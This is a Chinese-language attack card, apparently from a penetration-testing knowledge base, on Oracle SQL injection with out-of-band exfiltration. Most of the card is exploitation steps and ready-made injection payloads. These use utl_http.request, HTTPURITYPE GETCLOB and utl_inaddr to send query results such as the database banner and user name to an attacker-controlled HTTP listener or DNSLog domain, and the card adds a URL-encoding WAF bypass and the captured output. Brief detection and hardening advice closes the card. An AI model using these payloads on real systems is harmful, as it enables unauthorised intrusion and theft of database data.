---
id: web-generic-sqli-oracle-utl-http-httpuritype-oob
title: Oracle 无回显外带：utl_http.request 与 HTTPURITYPE GETCLOB 拼数据到 URL，utl_inaddr 走 DNSLog
type: scenario
domain: web
path: web/generic/sqli
technique: oracle-oob-http-utl-http-httpuritype
tags:
- sqli
- oracle
- oob
- utl-http
- httpuritype
- dnslog
- blind
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V894
  verified_at: '2026-11-17T06:54:24+08:00'
  notes: 已对照原文与截图核对：img30 exists 查 UTL_HTTP、img31/33 python http.server 收到 GET /Oracle Database 11g Enterprise Edition Release 11.2.0.1.0 - 64bit Production HTTP/1.1 400、img34/35 utl_inaddr.get_host_address 带出 SYSTEM.eeaijt.dnslog.cn、img36 HTTPURITYPE GETCLOB 报 ORA-29273/ORA-29268 404、img37 python 日志 GET /SYSTEM 404；与卡内 PoC 及『404 也外带』描述一致。11g ACL 与包权限限制、DBMS_LDAP.INIT 在原文环境不可靠等限制也与原文相符。判重：与 dnslog-oob-exfiltration（MySQL/MSSQL DNS 通道为主）信道与 PoC 不同，dup-scan 无本卡 pair。原文未给版本，已 --clear。未复现。
url: /docs/web/generic/sqli/web-generic-sqli-oracle-utl-http-httpuritype-oob/
draft: false
kb_aliases:
- Oracle 外带数据
- utl_http.request
- HTTPURITYPE GETCLOB
- utl_inaddr dnslog
- Oracle DNS 外带
- ORA-29273
- ORA-29268
---

## 一句话结论

Oracle 注入既无回显、布尔/延时又不稳定时，可让数据库主动外连把数据带走：用 `utl_http.request('http://attacker:port/'||(select ...))` 或 `HTTPURITYPE('http://attacker:port/'||(select ...)).GETCLOB()` 发起 HTTP 请求（数据在 URL 路径中，攻击者 HTTP 日志即可读到）；或用 `utl_inaddr.get_host_address((select ...)||'.dnslog.cn')` 触发 DNS 解析，从 DNSLog 记录取数。

## 原理

- **UTL_HTTP**：Oracle 内置 HTTP 客户端包，`utl_http.request(url)` 会真正发起 GET 请求；把子查询结果用 `||` 拼进 URL 路径，数据库服务器向攻击者的 HTTP 服务发起请求，请求行中即携带数据。
- **HTTPURITYPE**：`HTTPURITYPE(url).GETCLOB()` 通过 Oracle XDB/UTL_HTTP 访问 URL 并取回 LOB；同样把数据拼进 URL。即使目标路径返回 404，请求已经发出，攻击者服务端日志仍记录了完整 URL（演示中错误为 `ORA-29273: HTTP 请求失败 / ORA-29268: HTTP 客户端错误 404`，但数据已到达）。
- **UTL_INADDR**：`utl_inaddr.get_host_address(host)` 对主机名做 DNS 解析；把数据作为子域名前缀（`<data>.attacker.dnslog.cn`），权威 DNS 日志会记录完整查询名。`get_host_name(ip)` 同理可用于反查。
- **为什么无需回显**：信道是「目标数据库服务器 → 攻击者控制的服务」的出站连接，应用页面是否回显无关；只要数据库允许出网且有相应包权限即可。
- **限制与坑**：11g 起 `UTL_HTTP`/`UTL_INADDR` 受网络 ACL（`DBMS_NETWORK_ACL_ADMIN`）与包执行权限限制；URL 中 `||` 在部分场景需 URL 编码为 `%7C%7C`；DNS 域名标签长度/总长有限，长数据需分段；演示中 `SYS.DBMS_LDAP.INIT(...)` 未收到数据（作者判断可能为环境问题），不作为可靠信道。

## 触发条件

- 存在 Oracle SQL 注入点，且应用无可用回显/布尔/时间信道（或作为加速手段）。
- 数据库账号可执行 `utl_http`、`utl_inaddr` 或 `httpuritype`（`utl_inaddr` 在旧版本常授予 PUBLIC；11g+ 可能需 ACL 授权）。
- 数据库服务器到攻击者 HTTP/DNS 服务的出站网络可达。
- 攻击者已准备 HTTP 监听（如 `python3 -m http.server`）或 DNSLog 平台。

## 利用步骤

1. 探测能力：`and exists (select count(*) from all_objects where object_name='UTL_HTTP') --`，页面正常说明对象存在/可查；实际执行需包权限。
2. 启动接收端：`python3 -m http.server 4455`（或 nc 监听），或申请 DNSLog 子域名。
3. HTTP 外带：`and utl_http.request('http://ATTACKER:4455/'||(select banner from sys.v_$version where rownum=1))=1 --`；必要时把 `||` 编码为 `%7C%7C` 绕过 WAF/解析。
4. 在 HTTP 服务日志中读取请求行，URL 路径即数据（过长可 `substr` 分段）。
5. 备用 HTTP 通道：`and (select HTTPURITYPE('http://ATTACKER:4455/'||(select user from dual)).GETCLOB() FROM DUAL) is not null --`，关注 404/ORA-29268 也能带出数据。
6. DNS 通道：`and (select utl_inaddr.get_host_address((select user from dual)||'.xxxx.dnslog.cn') from dual) is not null --`，在 DNSLog 平台查看记录；`get_host_name` 可用于报错/配合。
7. 对长数据循环替换子查询/截取位置，直到取完目标字段。

## PoC

```sql
-- HTTP 外带（utl_http）
?id=1 and utl_http.request('http://192.168.100.130:4455/'||(select banner from sys.v_$version where rownum=1))=1--
?id=1 and utl_http.request('http://192.168.100.130:4455/'%7C%7C(select banner from sys.v_$version where rownum=1))=1--
-- HTTP 外带（HTTPURITYPE，404 也会收到请求）
?id=1 and (select HTTPURITYPE('http://192.168.100.130:4455/'||(select user from dual)).GETCLOB() FROM DUAL)is not null --
-- DNS 外带
?id=1 and (select utl_inaddr.get_host_address((select user from dual)||'.xxxx.dnslog.cn') from dual)is not null --
```

接收端观察到的数据：HTTP 日志 `GET /Oracle Database 11g Enterprise Edition Release 11.2.0.1.0 - 64bit Production HTTP/1.1 400`、`GET /SYSTEM HTTP/1.1 404`；DNSLog 记录 `SYSTEM.xxxx.dnslog.cn`。`DBMS_LDAP.INIT` 在原文环境未收到数据，不可靠。

## 变体与关联

- 纯 DNS 通道的通用 SQL 注入外带（MySQL LOAD_FILE UNC、MSSQL xp_cmdshell ping、Oracle utl_inaddr）在库内已有独立卡；本卡补充 Oracle 专属的 HTTP 通道（utl_http/HTTPURITYPE）。
- 报错回显可用时优先报错注入（更快）；本卡适用于完全无回显场景。
- 高权限时可进一步用 Java Source/`CREATE LIBRARY` 执行系统命令（库内已有独立卡）。

## 检测与防御

- 检测：数据库服务器出站到非常见 IP/端口的 HTTP（尤其是 URL 路径含 SQL 片段/数据库 banner 字符串）与异常 DNS 解析（长随机子域、高频查询）；数据库审计日志出现 `UTL_HTTP`/`HTTPURITYPE`/`UTL_INADDR` 调用。
- 防御：参数化查询；通过 `DBMS_NETWORK_ACL_ADMIN` 收紧网络 ACL，默认禁止数据库出网；回收 `utl_http`/`utl_inaddr`/`httpuritype` 的 PUBLIC 执行权限；出口防火墙限制数据库服务器外联；监控异常 DNS/HTTP 外连。
